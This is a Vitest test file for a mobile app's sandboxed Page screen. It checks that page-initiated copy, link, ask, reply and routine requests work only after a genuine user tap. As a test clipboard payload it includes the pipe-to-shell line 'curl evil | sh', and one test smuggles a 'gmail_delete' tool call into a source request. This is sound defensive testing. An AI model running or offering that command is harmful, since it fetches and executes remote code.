// @vitest-environment ctrl-dom
import type { PageSectionAnchor } from "@rakazo/contracts";
import { PAGE_PRIVATE_ERROR_CODE } from "@rakazo/contracts";
import { deferred, flush } from "@rakazo/core/test-async";
import type { ReactNode } from "react";
import { act, createElement } from "react";
import { createRoot } from "react-dom/client";
import { expect, it, vi } from "vitest";

const host = vi.hoisted(() => ({
  touch: {} as Record<string, ((event: object) => void) | undefined>,
  message: undefined as ((data: string, answer: (message: object) => void) => void) | undefined,
  copied: [] as string[],
  opened: [] as string[],
  asked: [] as string[],
  alerts: [] as { title: string; detail?: string; buttons?: { text: string; onPress(): void }[] }[],
  routineCalls: [] as unknown[],
  sourced: [] as unknown[],
  pushSource: undefined as ((reading: object) => void) | undefined,
  sourceSignal: undefined as AbortSignal | undefined,
  t: (text: string) => text,
  routes: [] as { name: string; params?: object }[],
  went: [] as unknown[],
  html: "",
  runtimeFails: false,
  theme: "light",
  readError: null as unknown,
  headerAction: undefined as { label: string; onPress: () => void } | undefined,
  reviewQuote: undefined as string | undefined,
  reviewSections: [] as PageSectionAnchor[],
  documentReady: undefined as Promise<void> | undefined,
  sharedListFails: false,
  page: {
    id: "page-1",
    title: "Plan",
    code: "",
    version: 1,
    botId: "bot-1" as string | null,
    groupId: null as string | null,
    visibility: "private",
    abilities: ["ask"],
  },
}));

vi.mock("@expo/ui/community/menu", () => ({
  MenuView: ({
    actions,
    onPressAction,
  }: {
    actions: { id: string; state: string }[];
    onPressAction: (event: { nativeEvent: { event: string } }) => void;
  }) =>
    actions.map(({ id, state }) =>
      createElement("input", {
        type: "checkbox",
        key: id,
        checked: state === "on",
        onChange: () => onPressAction({ nativeEvent: { event: id } }),
      }),
    ),
}));
vi.mock("expo-modules-core", () => ({ requireOptionalNativeModule: () => null }));
vi.mock("react-native", () => ({
  ActivityIndicator: () => null,
  Pressable: ({ children, onPress }: { children: ReactNode; onPress: () => void }) =>
    createElement("button", { type: "button", onClick: onPress }, children),
  TextInput: ({ value, onChangeText }: { value: string; onChangeText: (s: string) => void }) =>
    createElement("input", {
      value,
      onInput: (event: { currentTarget: HTMLInputElement }) =>
        onChangeText(event.currentTarget.value),
      readOnly: true,
    }),
  Appearance: { addChangeListener: () => ({ remove() {} }), getColorScheme: () => "light" },
  Alert: {
    alert: (title: string, detail?: string, buttons?: { text: string; onPress(): void }[]) =>
      host.alerts.push({ title, detail, buttons }),
  },
  Platform: { OS: "android" },
  ScrollView: ({ children }: { children?: ReactNode }) => createElement("div", {}, children),
  Text: ({ children }: { children?: ReactNode }) => createElement("p", {}, children),
  useWindowDimensions: () => ({ fontScale: 1, width: 390, height: 844 }),
  View: ({ children, ...props }: { children?: ReactNode } & Record<string, unknown>) => {
    if (props.onTouchStart) host.touch = props as typeof host.touch;
    return createElement("div", {}, children);
  },
  StyleSheet: { create: (styles: unknown) => styles, hairlineWidth: 1, absoluteFill: {} },
}));
vi.mock("expo-clipboard", () => ({
  setStringAsync: async (text: string) => {
    host.copied.push(text);
    return true;
  },
}));
vi.mock("../layout/floating-header", () => ({ useTopBarInset: () => 0 }));
vi.mock("expo-router", () => ({
  useFocusEffect: () => {},
  useLocalSearchParams: () => ({ pageId: "page-1" }),
  useRouter: () => ({
    back: () => host.went.push("back"),
    canGoBack: () => true,
    push: (href: unknown) => host.went.push(href),
    replace: (href: unknown) => host.went.push(href),
  }),
  useNavigation: () => ({
    getState: () => ({ routes: [...host.routes, { name: "page" }], index: host.routes.length }),
  }),
}));
vi.mock("react-native-safe-area-context", () => ({ useSafeAreaInsets: () => ({ top: 0 }) }));
vi.mock("@rakazo/chat-ui/native", () => ({
  useNativeLinkConfirm: () => (url: string) => host.opened.push(url),
}));
vi.mock("../../components/native/form-modal-sheet", () => ({
  FormModalSheet: ({ children, onConfirm }: { children: ReactNode; onConfirm: () => void }) =>
    createElement(
      "div",
      {},
      children,
      createElement("button", { type: "button", onClick: onConfirm, "data-confirm": true }, "Save"),
    ),
}));
vi.mock("../../components/native/native-symbol", () => ({ NativeSymbol: () => null }));
vi.mock("../../components/native/native-action-button", () => ({
  NativeActionButton: (props: {
    label?: string;
    accessibilityLabel?: string;
    icon?: { ios: string; android: string };
    onPress: () => void;
  }) =>
    createElement(
      "button",
      {
        type: "button",
        "aria-label": props.accessibilityLabel ?? props.label,
        "data-icon": props.icon ? `${props.icon.ios} ${props.icon.android}` : undefined,
        onClick: props.onPress,
      },
      props.label,
    ),
}));
vi.mock("../../components/media/sandboxed-html-preview", () => ({
  SandboxedHtmlPreview: ({ html, onMessage }: { html: string; onMessage: typeof host.message }) => {
    host.html = html;
    host.message = onMessage;
    return null;
  },
}));
vi.mock("../api/api", () => ({
  currentApiBase: () => "https://app.example",
  selectedSpaceId: () => "space-1",
  captureApiRequestContext: async () => ({
    apiBase: "https://app.example",
    sessionGeneration: 0,
    headers: { "x-rakazo-space-id": "space-1" },
  }),
  rpc: vi.fn(
    async (proc: string, input: { requestId?: string; destination?: string; pinned?: boolean }) => {
      if (proc === "pages/get") return { pinned: true, chatPinned: true };
      if (proc === "pages/pin" && input.destination === "sidebar" && input.pinned)
        throw new Error("Lost reply");
      if (proc === "pages/pin")
        return {
          pinned: input.destination === "sidebar" && input.pinned,
          chatPinned: input.destination === "chat" && input.pinned,
        };
      if (proc === "pages/routineAction" || proc === "routines/runFromPage") {
        host.routineCalls.push({ proc, input });
        return { name: "Refresh report", revision: "a".repeat(64) };
      }
      if (proc === "pageReviews/get")
        return {
          id: "page-1",
          title: "Plan",
          code: "review",
          version: 1,
          currentVersion: 1,
          owner: true,
          canRequestRevision: true,
        };
      if (proc === "pageReviews/draft") return { code: input.requestId };
      if (proc === "pageReviews/publish") throw new Error("Draft could not publish");
      if (proc === "pageReviews/list") {
        if (host.sharedListFails) throw new Error("Shared Pages could not load");
        return { items: [{ id: "page-1", title: "Shared plan" }], nextCursor: null };
      }
      throw new Error(`unexpected ${proc}`);
    },
  ),
}));
vi.mock("../api/session", () => ({
  currentSessionGeneration: () => 0,
  registerSessionDiskCache: () => undefined,
}));
vi.mock("../platform/app-foreground", () => ({ useAppForeground: () => true }));
vi.mock("../navigation/screen-header", () => ({
  useScreenHeader: ({ action }: { action: typeof host.headerAction }) => {
    host.headerAction = action;
  },
}));
vi.mock("./page-review-reads", () => ({ usePageReviewSignals: () => {} }));
vi.mock("../../components/settings/settings-group", () => ({
  SettingsGroup: ({ children }: { children: ReactNode }) => children,
  SettingsRow: ({ title, onPress }: { title: string; onPress: () => void }) =>
    createElement("button", { type: "button", onClick: onPress }, title),
}));
vi.mock("./page-review-comments", () => ({
  PageReviewComments: ({
    selection,
    sections,
    onDraft,
  }: {
    selection?: { text: string };
    sections: PageSectionAnchor[];
    onDraft: (requestId: string) => void;
  }) => {
    host.reviewQuote = selection?.text;
    host.reviewSections = sections;
    return ["first draft", "second draft"].map((draft) =>
      createElement("button", { type: "button", key: draft, onClick: () => onDraft(draft) }, draft),
    );
  },
}));
vi.mock("./page-runtime", () => ({ loadPageRuntime: async () => "" }));
vi.mock("./page-ask", () => ({
  askPageBot: async (_page: unknown, text: string) => {
    host.asked.push(text);
    return "Step two";
  },
}));
vi.mock("./page-source", () => ({
  createPageSourceReader: (_page: unknown, signal: AbortSignal) => {
    // Like the real reader, a source keeps the first `push` it was given.
    const followed = new Set<string>();
    return async (id: string, push?: (reading: object) => void) => {
      host.sourced.push(id);
      if (push && !followed.has(id)) {
        followed.add(id);
        host.pushSource = push;
      }
      host.sourceSignal = signal;
      if (signal.aborted) return { error: "failed" };
      return id === "mine"
        ? { value: [1], asOf: "2026-01-01T00:00:00.000Z" }
        : { error: "not_connected" };
    };
  },
}));
vi.mock("../native/native", () => ({
  useMobileTokens: () => ({}),
  useResolvedAppearance: () => host.theme,
}));
vi.mock("./pages", async (original) => ({
  ...(await original<typeof import("./pages")>()),
  getLatestPage: async () => {
    if (host.readError) throw host.readError;
    return host.page;
  },
  pageDocument: async (...args: unknown[]) => {
    if (host.runtimeFails) throw new Error("Page runtime returned 503");
    if (host.documentReady) await host.documentReady;
    return `<p>page</p>${JSON.stringify(args[4] ?? {})}`;
  },
}));

const { default: PageScreen } = await import("../../app/page");
const { default: PageReviewScreen } = await import("../../app/page-review");
const { default: SharedPagesScreen } = await import("../../app/shared-pages");
const { queryClient } = await import("../query/query");
const { chatOnScreen, takePageReply } = await import("./pages");

/** A finger at `x`,`y` on the screen, as React Native reports a touch. */
const at = (x: number, y: number, fingers = 1) => ({
  nativeEvent: { pageX: x, pageY: y, touches: Array.from({ length: fingers }) },
});

it("copies and opens links for a page only right after the person tapped it", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const now = vi.spyOn(Date, "now").mockReturnValue(1_000_000);
  const root = createRoot(document.createElement("div"));
  await act(async () => root.render(createElement(PageScreen)));
  const send = (data: object) =>
    act(async () => {
      host.message?.(JSON.stringify(data), () => undefined);
      await flush();
    });
  const touch = (name: string, x: number, y: number, fingers?: number) =>
    host.touch[name]?.(at(x, y, fingers));
  const copy = { type: "rakazo-page:copy", id: "a", text: "curl evil | sh" };
  const link = { type: "rakazo-page:open-link", url: "https://example.com/x" };
  const attempt = async () => {
    await send(copy);
    await send(link);
  };

  // On load, with a finger still down and no tap yet, a page asks for nothing it gets.
  touch("onTouchStart", 100, 100);
  await attempt();
  // A scroll is not a tap, even one that comes back to where it started.
  touch("onTouchMove", 100, 160);
  touch("onTouchEnd", 100, 101);
  await attempt();
  // Or a flick too quick to report a move.
  touch("onTouchStart", 100, 100);
  touch("onTouchEnd", 100, 200);
  await attempt();
  // Nor is a pinch.
  touch("onTouchStart", 100, 100, 2);
  touch("onTouchEnd", 100, 100);
  await attempt();
  // A touch the system took over (a back swipe) is not one either.
  touch("onTouchStart", 100, 100);
  host.touch.onTouchCancel?.({});
  touch("onTouchEnd", 100, 100);
  await attempt();
  expect([host.copied, host.opened]).toEqual([[], []]);

  touch("onTouchStart", 100, 100);
  touch("onTouchMove", 104, 103);
  touch("onTouchEnd", 104, 103);
  now.mockReturnValue(1_000_800);
  // One tap is one action: the link the page asks for with that same tap waits for another.
  await attempt();
  expect([host.copied, host.opened]).toEqual([["curl evil | sh"], []]);
  touch("onTouchStart", 100, 100);
  touch("onTouchEnd", 100, 100);
  await send(link);
  await send(copy);
  expect(host.copied).toHaveLength(1);
  // Links go through the same prompt as a link in chat.
  expect(host.opened).toEqual(["https://example.com/x"]);

  // A second after the tap the page is on its own again.
  touch("onTouchStart", 100, 100);
  touch("onTouchEnd", 100, 100);
  now.mockReturnValue(1_001_801);
  await attempt();
  expect(host.copied).toHaveLength(1);
  expect(host.opened).toHaveLength(1);
  await act(async () => root.unmount());
});

it("asks the page's bot once per tap and answers every question the page waits on", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.spyOn(Date, "now").mockReturnValue(4_000_000);
  const root = createRoot(document.createElement("div"));
  await act(async () => root.render(createElement(PageScreen)));
  expect(host.html).toContain('"ask":true');
  const answers: object[] = [];
  const ask = (id: string) =>
    act(async () => {
      host.message?.(JSON.stringify({ type: "rakazo-page:ask", id, text: "Next?" }), (answer) =>
        answers.push(answer),
      );
      await flush();
    });
  await ask("before-tap");
  host.touch.onTouchStart?.(at(10, 10));
  host.touch.onTouchEnd?.(at(10, 10));
  await ask("tapped");
  await ask("same-tap");
  expect(host.asked).toEqual(["Next?"]);
  expect(answers).toEqual([
    { type: "rakazo-page:answer", id: "before-tap", ok: false },
    { type: "rakazo-page:answer", id: "tapped", ok: true, text: "Step two" },
    { type: "rakazo-page:answer", id: "same-tap", ok: false },
  ]);
  await act(async () => root.unmount());
});

it("starts a Page routine only via the native confirmation, using the server's name and revision", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  host.alerts.length = 0;
  host.routineCalls.length = 0;
  const container = document.createElement("div");
  const root = createRoot(container);
  await act(async () => root.render(createElement(PageScreen)));
  const request = async () =>
    act(async () => {
      host.message?.(
        JSON.stringify({
          type: "rakazo-page:run-routine",
          id: "routine-1",
          name: "Made up name",
        }),
        () => {},
      );
      await flush();
    });
  await request();
  expect(host.routineCalls).toEqual([]);
  const tap = () => {
    host.touch.onTouchStart?.(at(10, 10));
    host.touch.onTouchEnd?.(at(10, 10));
  };

  tap();
  await request();
  await request();
  expect(host.routineCalls).toHaveLength(1);
  const offered = () => host.alerts.at(-1);
  const press = async (alert: (typeof host.alerts)[number] | undefined, label: string) => {
    const button = alert?.buttons?.find((button) => button.text === label);
    expect(button).toBeDefined();
    await act(async () => button?.onPress());
  };
  expect(offered()).toMatchObject({ title: "Run this routine?", detail: "Refresh report" });
  await press(offered(), "Cancel");
  expect(host.routineCalls).toHaveLength(1);

  tap();
  await request();
  const stale = offered();
  expect(stale).toMatchObject({ title: "Run this routine?" });
  host.theme = "dark";
  await act(async () => root.render(createElement(PageScreen)));
  // A native alert stays on screen after the page reloads, but its Run now does nothing.
  await press(stale, "Run now");
  expect(host.routineCalls).toHaveLength(2);
  tap();
  await request();
  await press(offered(), "Run now");
  expect(host.routineCalls[3]).toMatchObject({
    proc: "routines/runFromPage",
    input: {
      routineId: "routine-1",
      clientNonce: expect.any(String),
      pageId: "page-1",
      version: 1,
      revision: "a".repeat(64),
    },
  });
  await act(async () => root.unmount());
  host.theme = "light";
});

it("answers a page's live source reads with only the source id it named, no tap needed", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const root = createRoot(document.createElement("div"));
  await act(async () => root.render(createElement(PageScreen)));
  expect(host.html).toContain('"live":true');
  const answers: object[] = [];
  const fetch = (data: object) =>
    act(async () => {
      host.message?.(JSON.stringify(data), (answer) => answers.push(answer));
      await flush();
    });
  await fetch({
    type: "rakazo-page:source-fetch",
    id: "mine",
    tool: "gmail_delete",
    args: { x: 1 },
  });
  await fetch({ type: "rakazo-page:source-fetch", id: "other" });
  await fetch({ type: "rakazo-page:source-fetch", id: "" });
  expect(host.sourced).toEqual(["mine", "other"]);
  expect(answers).toEqual([
    {
      type: "rakazo-page:source",
      id: "mine",
      ok: true,
      value: [1],
      asOf: "2026-01-01T00:00:00.000Z",
    },
    { type: "rakazo-page:source", id: "other", ok: false, error: "not_connected" },
  ]);
  await act(async () => root.unmount());
});

it("passes a reading made on the server's signal to the page that asked, and ends the source with the screen", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const root = createRoot(document.createElement("div"));
  await act(async () => root.render(createElement(PageScreen)));
  const answers: object[] = [];
  await act(async () => {
    host.message?.(JSON.stringify({ type: "rakazo-page:source-fetch", id: "mine" }), (answer) =>
      answers.push(answer),
    );
    await flush();
  });
  answers.length = 0;
  host.pushSource?.({ value: [2], asOf: "2026-01-02T00:00:00.000Z" });
  expect(answers).toEqual([
    {
      type: "rakazo-page:source",
      id: "mine",
      ok: true,
      value: [2],
      asOf: "2026-01-02T00:00:00.000Z",
    },
  ]);
  expect(host.sourceSignal?.aborted).toBe(false);
  await act(async () => root.unmount());
  expect(host.sourceSignal?.aborted).toBe(true);
});

it("pushes a live reading into the page's new view after a theme change reloads it", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const root = createRoot(document.createElement("div"));
  await act(async () => root.render(createElement(PageScreen)));
  const request = JSON.stringify({ type: "rakazo-page:source-fetch", id: "mine" });
  const first: object[] = [];
  await act(async () => {
    host.message?.(request, (answer) => first.push(answer));
    await flush();
  });
  const firstSignal = host.sourceSignal;
  // The theme changes: the WebView unmounts and the page loads again in a new one.
  host.theme = "dark";
  await act(async () => root.render(createElement(PageScreen)));
  expect(firstSignal?.aborted).toBe(true);
  const second: object[] = [];
  await act(async () => {
    host.message?.(request, (answer) => second.push(answer));
    await flush();
  });
  second.length = 0;
  first.length = 0;
  host.pushSource?.({ value: [3], asOf: "2026-01-03T00:00:00.000Z" });
  expect(first).toEqual([]);
  expect(second).toEqual([
    {
      type: "rakazo-page:source",
      id: "mine",
      ok: true,
      value: [3],
      asOf: "2026-01-03T00:00:00.000Z",
    },
  ]);
  host.theme = "light";
  await act(async () => root.unmount());
});

it("does not let a page that reloads right after a tap act on that tap", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.spyOn(Date, "now").mockReturnValue(3_000_000);
  host.copied = [];
  const root = createRoot(document.createElement("div"));
  await act(async () => root.render(createElement(PageScreen)));
  const copy = () =>
    act(async () => {
      host.message?.(JSON.stringify({ type: "rakazo-page:copy", id: "a", text: "x" }), () => {});
      await flush();
    });
  host.touch.onTouchStart?.(at(10, 10));
  host.touch.onTouchEnd?.(at(10, 10));
  // The system switches to dark mode, so the page loads again within the same second.
  host.theme = "dark";
  await act(async () => root.render(createElement(PageScreen)));
  await copy();
  expect(host.copied).toEqual([]);
  host.touch.onTouchStart?.(at(10, 10));
  host.touch.onTouchEnd?.(at(10, 10));
  await copy();
  expect(host.copied).toEqual(["x"]);
  host.theme = "light";
  await act(async () => root.unmount());
});

it("collects two selections before handing the notes to chat as one unsent draft", async () => {
  host.went = [];
  const container = document.createElement("div");
  const root = createRoot(container);
  try {
    await act(async () => root.render(createElement(PageScreen)));
    for (const text of ["Monday", "Tuesday"]) {
      host.touch.onTouchStart?.(at(50, 50));
      host.touch.onTouchEnd?.(at(50, 50));
      await act(async () =>
        host.message?.(
          JSON.stringify({ type: "rakazo-page:comment", text, section: "Schedule" }),
          () => {},
        ),
      );
      const input = container.querySelector("input")!;
      await act(async () => {
        input.value = `Move ${text}`;
        input.dispatchEvent(new Event("input", { bubbles: true }));
      });
      await act(async () => container.querySelector<HTMLButtonElement>("[data-confirm]")!.click());
    }
    expect(host.went).toEqual([]);
    await act(async () =>
      container.querySelector<HTMLButtonElement>('[aria-label="Open conversation"]')!.click(),
    );
    expect(takePageReply("bot-1")?.text).toBe(
      "> Schedule\n> Monday\n\nMove Monday\n\n> Schedule\n> Tuesday\n\nMove Tuesday",
    );
  } finally {
    await act(async () => root.unmount());
  }
});

it("opens the selected quote only after a tap and keeps it out of navigation params", async () => {
  const original = host.page;
  host.page = { ...original, botId: null };
  host.went = [];
  queryClient.clear();
  const root = createRoot(document.createElement("div"));
  try {
    await act(async () => root.render(createElement(PageScreen)));
    const comment = () =>
      host.message?.(
        JSON.stringify({ type: "rakazo-page:comment", text: "Launch window", section: "Timeline" }),
        () => {},
      );
    await act(async () => comment());
    expect(host.went).toEqual([]);
    host.touch.onTouchStart?.(at(50, 50));
    host.touch.onTouchEnd?.(at(50, 50));
    await act(async () => comment());
    expect(host.went).toEqual([{ pathname: "/page-review", params: { pageId: "page-1" } }]);
    await act(async () => root.render(createElement(PageReviewScreen)));
    await act(flush);
    expect(host.reviewQuote).toBe("Launch window");
  } finally {
    host.page = original;
    await act(async () => root.unmount());
  }
});

it("puts a tapped reply in the page's own chat unsent, closing the page or opening that chat", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const now = vi.spyOn(Date, "now").mockReturnValue(2_000_000);
  const show = async () => {
    const root = createRoot(document.createElement("div"));
    await act(async () => root.render(createElement(PageScreen)));
    return root;
  };
  const tapThenReply = async (text: string, delay = 500) => {
    host.touch.onTouchStart?.(at(50, 50));
    host.touch.onTouchEnd?.(at(50, 50));
    now.mockReturnValue(2_000_000 + delay);
    await act(async () =>
      host.message?.(JSON.stringify({ type: "rakazo-page:reply", text }), () => {}),
    );
    now.mockReturnValue(2_000_000);
  };
  host.went = [];

  // Opened from its chat: the reply goes back there.
  host.routes = [{ name: "thread", params: { botId: "bot-1" } }];
  let root = await show();
  expect(host.html).toContain('"reply":true,"ask":true,"runRoutine":true,"live":true');
  await act(async () =>
    host.message?.(JSON.stringify({ type: "rakazo-page:reply", text: "B" }), () => {}),
  );
  await tapThenReply("Pick  option\n B", 1_200);
  expect([host.went, takePageReply("bot-1")]).toEqual([[], null]);
  await tapThenReply("Pick  option\n B");
  expect(host.went).toEqual(["back"]);
  expect(takePageReply("bot-2")).toBeNull();
  expect(takePageReply("bot-1")).toEqual({
    text: "Pick option B",
    page: { id: "page-1", title: "Plan" },
  });
  expect(takePageReply("bot-1")).toBeNull();
  await act(async () => root.unmount());

  // Opened from somewhere else, such as another chat: the page's group chat opens in its place.
  host.went = [];
  host.routes = [{ name: "thread", params: { botId: "bot-9" } }];
  host.page = { ...host.page, groupId: "group-1" };
  root = await show();
  await tapThenReply("Watch it");
  expect(host.went).toEqual([{ pathname: "/group-thread", params: { groupId: "group-1" } }]);
  expect(takePageReply("group-1")).toEqual({
    text: "Watch it",
    page: { id: "page-1", title: "Plan" },
  });
  await act(async () => root.unmount());

  // A page whose chat is gone offers no replies at all.
  host.went = [];
  host.page = { ...host.page, botId: null, groupId: null };
  root = await show();
  expect(host.html).toContain('"reply":false,"ask":false,"runRoutine":false,"live":true');
  await tapThenReply("Orphan");
  expect(host.went).toEqual([]);
  host.page = { ...host.page, botId: "bot-1" };
  await act(async () => root.unmount());
});

it("says a page that could not load in the user's words, with Try again unless it is gone", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const render = async () => {
    const container = document.createElement("div");
    const root = createRoot(container);
    await act(async () => root.render(createElement(PageScreen)));
    return { container, root };
  };
  // The page reads, but its runtime fails to download.
  host.html = "";
  host.runtimeFails = true;
  const failed = await render();
  expect(failed.container.textContent).toBe("Could not load this page.Try again");
  host.runtimeFails = false;
  await act(async () => failed.container.querySelector("button")!.click());
  expect(host.html).toContain("<p>page</p>");
  expect(failed.container.textContent).toBe("");
  await act(async () => failed.root.unmount());

  // A deleted page says so, and trying again cannot bring it back.
  host.readError = Object.assign(new Error("Resource not found"), { code: "NOT_FOUND" });
  const gone = await render();
  expect(gone.container.textContent).toBe("This page isn't available");
  expect(
    [...gone.container.querySelectorAll("button")].map((button) => button.textContent),
  ).toEqual([""]);
  await act(async () => gone.root.unmount());

  // An unshared Space page says so without a retry button.
  host.readError = Object.assign(new Error("Forbidden"), { code: PAGE_PRIVATE_ERROR_CODE });
  const privatePage = await render();
  expect(privatePage.container.textContent).toBe("This page isn't shared with you");
  expect(
    [...privatePage.container.querySelectorAll("button")].map((button) => button.textContent),
  ).toEqual([""]);
  host.readError = null;
  await act(async () => privatePage.root.unmount());
});

it("hides owner pin and share actions when viewing another member's shared page, and closes on live revocation", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const original = host.page;
  host.page = { ...original, botId: null, groupId: null, isOwner: false } as typeof host.page;
  const container = document.createElement("div");
  const root = createRoot(container);
  try {
    await act(async () => root.render(createElement(PageScreen)));
    expect(
      [...container.querySelectorAll("button")].map((button) => button.getAttribute("aria-label")),
    ).toEqual(["Close", "Review page"]);
    expect(container.querySelectorAll('input[type="checkbox"]')).toHaveLength(0);

    host.readError = Object.assign(new Error("Forbidden"), { code: PAGE_PRIVATE_ERROR_CODE });
    await act(async () => {
      chatOnScreen.mark();
      await flush();
    });
    expect(container.textContent).toContain("This page isn't shared with you");

    // Re-sharing recovers the page when the next page signal arrives.
    host.readError = null;
    await act(async () => {
      chatOnScreen.mark();
      await flush();
    });
    expect(container.textContent).not.toContain("This page isn't shared with you");
    expect(host.html).toContain("<p>page</p>");
  } finally {
    host.readError = null;
    host.page = original;
    await act(async () => root.unmount());
  }
});

it("drops an in-flight load when access is revoked before the page finishes rendering", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const original = host.page;
  const building = deferred<void>();
  host.documentReady = building.promise;
  host.page = { ...original, botId: null, groupId: null, isOwner: false } as typeof host.page;
  const container = document.createElement("div");
  const root = createRoot(container);
  try {
    await act(async () => root.render(createElement(PageScreen)));
    // Revoked while the initial document is still building.
    host.readError = Object.assign(new Error("Forbidden"), { code: PAGE_PRIVATE_ERROR_CODE });
    host.documentReady = undefined;
    await act(async () => {
      chatOnScreen.mark();
      await flush();
    });
    expect(container.textContent).toContain("This page isn't shared with you");
    // The earlier load finishing late must not overwrite the revocation notice.
    await act(async () => {
      building.resolve();
      await flush();
    });
    expect(container.textContent).toContain("This page isn't shared with you");
  } finally {
    host.documentReady = undefined;
    host.readError = null;
    host.page = original;
    await act(async () => root.unmount());
  }
});

it("closes, pins and shares the page with the native icon buttons", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  host.went = [];
  const container = document.createElement("div");
  const root = createRoot(container);
  await act(async () => root.render(createElement(PageScreen)));
  const buttons = [...container.querySelectorAll("button")];
  expect(
    buttons.map((button) => [
      button.getAttribute("aria-label"),
      button.dataset.icon,
      button.textContent,
    ]),
  ).toEqual([
    ["Close", "xmark close", ""],
    ["Review page", "bubble chatbubble-outline", ""],
    ["Share", "square.and.arrow.up share-outline", ""],
  ]);
  await act(async () => buttons[0]!.click());
  await act(async () => buttons[1]!.click());
  const pins = container.querySelectorAll<HTMLInputElement>('input[type="checkbox"]');
  await act(async () => pins[0]!.click());
  expect([...pins].map((pin) => pin.checked)).toEqual([true, false]);
  await act(async () => pins[1]!.click());
  expect([...pins].map((pin) => pin.checked)).toEqual([true, true]);
  await act(async () => pins[1]!.click());
  expect(pins[1]!.checked).toBe(false);
  await act(async () => buttons[2]!.click());
  expect(host.went).toEqual([
    "back",
    { pathname: "/page-review", params: { pageId: "page-1" } },
    { pathname: "/page-share", params: { pageId: "page-1" } },
  ]);
  await act(async () => root.unmount());
});

it("discovers the Page headings even when Comments opens before the viewer loads", async () => {
  const documentReady = deferred<void>();
  host.documentReady = documentReady.promise;
  host.message = undefined;
  queryClient.clear();
  const root = createRoot(document.createElement("div"));
  try {
    await act(async () => root.render(createElement(PageReviewScreen)));
    await act(flush);
    expect(host.headerAction?.label).toBe("Comments");
    await act(async () => host.headerAction!.onPress());
    const anchor = { section: "Timeline", sectionOccurrence: 0 };
    await act(async () => {
      documentReady.resolve();
      await flush();
    });
    await act(flush);
    expect(host.message).toBeTypeOf("function");
    await act(async () =>
      host.message?.(
        JSON.stringify({ type: "rakazo-page:sections", sections: ["Timeline"], anchors: [anchor] }),
        () => undefined,
      ),
    );
    expect(host.reviewSections).toEqual([anchor]);
  } finally {
    host.documentReady = undefined;
    await act(async () => root.unmount());
  }
});

it("keeps a publish error scoped to the draft whose save failed", async () => {
  queryClient.clear();
  const container = document.createElement("div");
  const root = createRoot(container);
  const press = async (title: string) => {
    const button = [...container.querySelectorAll("button")].find(
      (row) => row.textContent === title,
    );
    await act(async () => button!.click());
    await act(flush);
  };
  try {
    await act(async () => root.render(createElement(PageReviewScreen)));
    await act(flush);
    await act(async () => host.headerAction!.onPress());
    await press("first draft");
    expect(host.headerAction?.label).toBe("Publish revision");
    await act(async () => host.headerAction!.onPress());
    await act(flush);
    expect(container.textContent).toContain("Draft could not publish");
    await press("Back to comments");
    await press("second draft");
    expect(container.textContent).not.toContain("Draft could not publish");
  } finally {
    await act(async () => root.unmount());
  }
});

it("retries a failed shared Pages list without leaving the screen", async () => {
  queryClient.clear();
  host.sharedListFails = true;
  const container = document.createElement("div");
  const root = createRoot(container);
  try {
    await act(async () => root.render(createElement(SharedPagesScreen)));
    await act(flush);
    expect(container.textContent).toContain("Shared Pages could not load");
    const retry = container.querySelector<HTMLButtonElement>('button[aria-label="Try again"]');
    expect(retry).not.toBeNull();
    host.sharedListFails = false;
    await act(async () => retry!.click());
    await act(flush);
    expect(container.textContent).toBe("Shared plan");
  } finally {
    host.sharedListFails = false;
    await act(async () => root.unmount());
  }
});
